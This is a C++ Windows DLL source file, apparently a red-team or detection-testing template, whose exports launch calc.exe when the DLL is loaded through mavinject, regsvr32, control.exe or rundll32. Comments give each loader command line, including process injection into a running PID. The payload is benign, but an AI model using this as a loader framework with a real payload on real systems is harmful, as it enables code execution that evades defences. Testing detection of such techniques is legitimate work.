// dllmain.cpp : Definiert den Einstiegspunkt für die DLL-Anwendung.
#include "pch.h"
#include <windows.h>
#include <shellapi.h>
#include <cpl.h>
#include <stdio.h>

void msg_box() {
    MessageBoxA(NULL, "Action performed!", "Info", MB_OK);
}


bool calc_executed = false;
void exec_calc() {
    if (calc_executed)
        return;
    calc_executed = true;

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    CreateProcessA(
        "C:\\Windows\\System32\\calc.exe",
        NULL,    // Command line
        NULL,    // Process handle
        NULL,    // Thread handle
        FALSE,   // handle inheritance FALSE
        0,       // creation flags
        NULL,    // parent's environment block
        NULL,    // parent's starting directory 
        &si,     // STARTUPINFO
        &pi      // PROCESS_INFORMATION
    );
}

void perform_action() {
    // msg_box();
    exec_calc();
}

// mavinject.exe <pid> /INJECTRUNNING <full_path>\cpp_dll.dll
extern "C" __declspec(dllexport)
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH)
        perform_action();
    return TRUE;
}

// regsvr32.exe /s cpp_dll.dll
extern "C" __declspec(dllexport)
HRESULT __stdcall DllRegisterServer(void) {
    perform_action();
    return S_OK;
}

// regsvr32.exe /s /u cpp_dll.dll
extern "C" __declspec(dllexport)
HRESULT __stdcall DllUnregisterServer(void) {
    perform_action();
    return S_OK;
}

// regsvr32.exe /s /n /i cpp_dll.dll
extern "C" __declspec(dllexport)
HRESULT __stdcall DllInstall(BOOL bInstall, LPCWSTR cmdLine) {
    if(bInstall)
        perform_action();
    return S_OK;
}

// control.exe cpp_dll.dll
extern "C" __declspec(dllexport)
LONG CALLBACK CPlApplet(HWND hwndCpl, UINT uMsg, LPARAM lParam1, LPARAM lParam2) {
    if (uMsg == CPL_INIT)
        perform_action();
    return 0;
}

// rundll32.exe cpp_dll.dll,PerformAction
extern "C" __declspec(dllexport)
void CALLBACK PerformAction(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    perform_action();
}
